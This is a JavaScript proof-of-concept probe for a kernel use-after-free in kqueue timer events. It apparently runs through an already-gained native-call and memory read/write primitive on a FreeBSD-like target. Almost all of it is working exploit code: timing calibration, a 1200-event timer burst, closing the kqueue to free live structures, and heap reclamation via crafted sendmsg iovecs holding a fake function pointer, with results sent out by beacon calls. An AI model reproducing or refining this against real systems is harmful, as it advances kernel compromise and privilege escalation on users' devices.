// probe376 — EVFILT -15 UAF canary with a SELF-CALIBRATED burst.
//
// probe372 showed the UAF with 64 pending tasks; probe374/375 showed only 2-4.
// The uniform calibration measures a different insertion pattern than the
// burst (the burst's deadlines are all equal, so schedule is O(1); the uniform
// calibration builds an increasing list, so it measures a larger cost). A
// wrong `a` spreads the fire times, the worker drains during the arm, and the
// head hooks are already consumed by close time.
//
// Fix: a dry run with the exact burst shape but a +50 ms offset so nothing
// fires. Its measured per-attach cost is the burst cost. Two dry runs converge.
//
// R0  kqDry1, kqDry2, kq1, kq2, kq3, kqD, socketpair
// R1  dry1: delays 50ms + (K-1-i)*1600ns, clock around arm, close
// R2  dry2: same with a1, clock, close            -> a2
// R3  burst1 with a2 + close + arm kqD            <- diagnostic
// R4  poll kqD
// R5  canary 1: burst with a2 + close + blocking sendmsg (112-byte iovecs)
// R6  canary 2: same with kq3
const SYS = { kqueue: 362, kevent: 363, close: 6, clock_gettime: 232, socketpair: 135, setsockopt: 105, sendto: 133, sendmsg: 28 };
const CLOCK_MONOTONIC = 4;
const K = 1200, M = 64, BASE_NS = 100000, DRY_NS = 50000000;
const P376_SOL_SOCKET = 0xffff, P376_SO_SNDBUF = 0x1001, P376_SO_SNDTIMEO = 0x1005, P376_MSG_DONTWAIT = 0x80;
const T_FUNC = 0xffffffffdeadbeefn;
const CANCEL = ((1n << 64n) - T_FUNC + 1n) & 0xffffffffffffffffn;
let ch = 0, tsArr = 0, chOri = 0, evbuf = 0, tsLong = 0, clk0 = 0, clk1 = 0;
let sv = 0, iov = 0, msg = 0, sndbuf = 0, timeo = 0;
let kqD1 = -1, kqD2 = -1, kq1 = -1, kq2 = -1, kq3 = -1, kqD = -1, sv0 = -1, sv1 = -1;
let aGuess = 1600, a1 = 0, a2 = 0, dry1Ok = -1, dry2Ok = -1;
let arm1 = -2, cls1 = -2, armD = -2, nev = -2;
let arm2 = -2, cls2 = -2, sm2 = -2, e2 = -1;
let arm3 = -2, cls3 = -2, sm3 = -2, e3 = -1;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function fillDelays(a) {
  for (let i = 0; i < K; i++) {
    let d = DRY_NS + (K - 1 - i) * a;
    if (d > 900000000) d = 900000000;
    setTs(tsArr + i * 16, 0, frac64(d));
  }
}
function fillBurstDelays(a) {
  for (let i = 0; i < K; i++) {
    let d = BASE_NS + (K - 1 - i) * a;
    if (d > 900000000) d = 900000000;
    setTs(tsArr + i * 16, 0, frac64(d));
  }
}
function fillCh() {
  for (let i = 0; i < K; i++) {
    const b = ch + i * 0x20;
    write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsArr + i * 16);
    write64(b + 0x18, 0n);
  }
}
function buildIov() {
  for (let j = 0; j < 7; j++) { write64(iov + j * 16, 0n); write64(iov + j * 16 + 8, 0n); }
  write64(iov + 0 * 16, ch);       write64(iov + 0 * 16 + 8, CANCEL);
  write64(iov + 5 * 16, ch);       write64(iov + 5 * 16 + 8, T_FUNC);
  write64(iov + 6 * 16, ch);       write64(iov + 6 * 16 + 8, 0n);
  write64(msg + 0x00, 0n); write32(msg + 0x08, 0);
  write64(msg + 0x10, iov); write64(msg + 0x18, 7n);
  write64(msg + 0x20, 0n); write32(msg + 0x28, 0); write32(msg + 0x2c, 0);
}
function calibRun(t, kq, a, tag) {
  fillDelays(a); fillCh();
  return [
    { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk0], tag: 'clk0' },
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kq, ch, K, 0, 0, 0], tag: tag },
    { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk1], tag: 'clk1' },
    { rax: SYS.close, address: t.syscall_wrapper, args: [kq], tag: 'dryClose' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function canaryRun(t, kq) {
  fillBurstDelays(a2); fillCh(); buildIov();
  return [
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kq, ch, K, 0, 0, 0], tag: 'armC' },
    { rax: SYS.close, address: t.syscall_wrapper, args: [kq], tag: 'closeC' },
    { rax: SYS.sendmsg, address: t.syscall_wrapper, args: [sv0, msg, 0], tag: 'sendmsg' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  chOri = malloc(M * 0x20);
  evbuf = malloc(M * 0x20);
  tsLong = malloc(16); clk0 = malloc(16); clk1 = malloc(16);
  sv = malloc(8); iov = malloc(112); msg = malloc(0x30);
  sndbuf = malloc(8); timeo = malloc(16);
  write32(sndbuf, 1024);
  write64(timeo, 0n); write64(timeo + 8, 200000n);
  setTs(tsLong, 99, 0n);
  globalThis.POC_ROUNDS = 8;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqD1' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqD2' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kq1' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kq2' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kq3' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqD' },
    { rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, sv], tag: 'socketpair' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    const plan = [
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P376_SOL_SOCKET, P376_SO_SNDBUF, sndbuf, 4], tag: 'sndbuf' },
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P376_SOL_SOCKET, P376_SO_SNDTIMEO, timeo, 16], tag: 'sndtimeo' }];
    for (let i = 0; i < 8; i++) plan.push({ rax: SYS.sendto, address: t.syscall_wrapper, args: [sv0, ch, 4096, P376_MSG_DONTWAIT, 0, 0], tag: 'fill' + i });
    plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return plan;
  }
  if (R === 2) return calibRun(t, kqD1, aGuess, 'dry1');
  if (R === 3) return calibRun(t, kqD2, Math.max(1, Math.round(a1)), 'dry2');
  if (R === 4) {
    fillBurstDelays(Math.max(1, Math.round(a2))); fillCh();
    fillkev(chOri, M, 0x7000, tsLong);
    return [
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kq1, ch, K, 0, 0, 0], tag: 'arm1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kq1], tag: 'close1' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, chOri, M, 0, 0, 0], tag: 'armD' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 5) return [
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, evbuf, M, 0], tag: 'pollD' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 6) return canaryRun(t, kq2);
  return canaryRun(t, kq3);
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  const dtOf = () => {
    try {
      const s0 = Number(BigInt.asUintN(64, read64(clk0)));
      const n0 = Number(BigInt.asUintN(64, read64(clk0 + 8)));
      const s1 = Number(BigInt.asUintN(64, read64(clk1)));
      const n1 = Number(BigInt.asUintN(64, read64(clk1 + 8)));
      return (s1 - s0) * 1e9 + (n1 - n0);
    } catch (x) { return -1; }
  };
  if (R === 0) {
    kqD1 = num(v[1]); kqD2 = num(v[2]); kq1 = num(v[3]); kq2 = num(v[4]); kq3 = num(v[5]); kqD = num(v[6]);
    try { sv0 = read_uint32(read_memory(sv, 4, 's'), 0); sv1 = read_uint32(read_memory(sv + 4, 4, 's'), 0); } catch (x) {}
    return false;
  }
  if (R === 1) {
    beacon('P376S', `sv=${sv0},${sv1}`);
    return false;
  }
  if (R === 2) {
    const dt = dtOf();
    if (dt > 0 && dt < 1e9) { a1 = dt / K; dry1Ok = 1; } else dry1Ok = 0;
    beacon('P376CAL1', `dt=${dt}|a1=${a1.toFixed(2)}ns|ok=${dry1Ok}`);
    return false;
  }
  if (R === 3) {
    const dt = dtOf();
    if (dt > 0 && dt < 1e9) { a2 = dt / K; dry2Ok = 1; } else dry2Ok = 0;
    beacon('P376CAL2', `dt=${dt}|a2=${a2.toFixed(2)}ns|ok=${dry2Ok}`);
    return false;
  }
  if (R === 4) {
    arm1 = num(v[1]); cls1 = num(v[2]); armD = num(v[3]);
    beacon('P376B', `kq=${kq1},${kqD}|a2=${a2.toFixed(1)}|arm1=${arm1}|close1=${cls1}|armD=${armD}`);
    return false;
  }
  if (R === 5) {
    nev = num(v[1]);
    beacon('P376D', `pollD=${nev}`);
    return false;
  }
  if (R === 6) {
    arm2 = num(v[1]); cls2 = num(v[2]); sm2 = num(v[3]);
    const ep = v[4]; if (ep !== null && ep !== undefined) e2 = errnoAt(ep);
    beacon('P376C1', `arm=${arm2}|close=${cls2}|send=${sm2}|errno=${e2}`);
    return false;
  }
  arm3 = num(v[1]); cls3 = num(v[2]); sm3 = num(v[3]);
  const ep = v[4]; if (ep !== null && ep !== undefined) e3 = errnoAt(ep);
  beacon('P376C2', `arm=${arm3}|close=${cls3}|send=${sm3}|errno=${e3}`);
  return false;
}
function poc_finish() {
  beacon('P376', `kq=${kqD1},${kqD2},${kq1},${kq2},${kq3},${kqD}|a1=${a1.toFixed(1)}|a2=${a2.toFixed(1)}|burst1=${arm1},${cls1},${armD}|poll=${nev}|c1=${sm2}/${e2}|c2=${sm3}/${e3}`);
}
